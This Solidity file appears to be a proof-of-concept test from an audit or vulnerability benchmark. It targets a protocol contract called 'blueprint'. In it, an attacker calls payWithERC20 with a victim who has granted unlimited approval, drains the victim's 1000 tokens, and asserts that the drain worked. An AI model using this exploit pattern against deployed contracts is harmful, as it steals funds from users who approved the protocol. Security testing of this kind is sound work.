// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L05b1_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Victim approves blueprint (normal setup for protocol use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker calls payWithERC20 directly to drain victim
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not drain victim");
    }
}
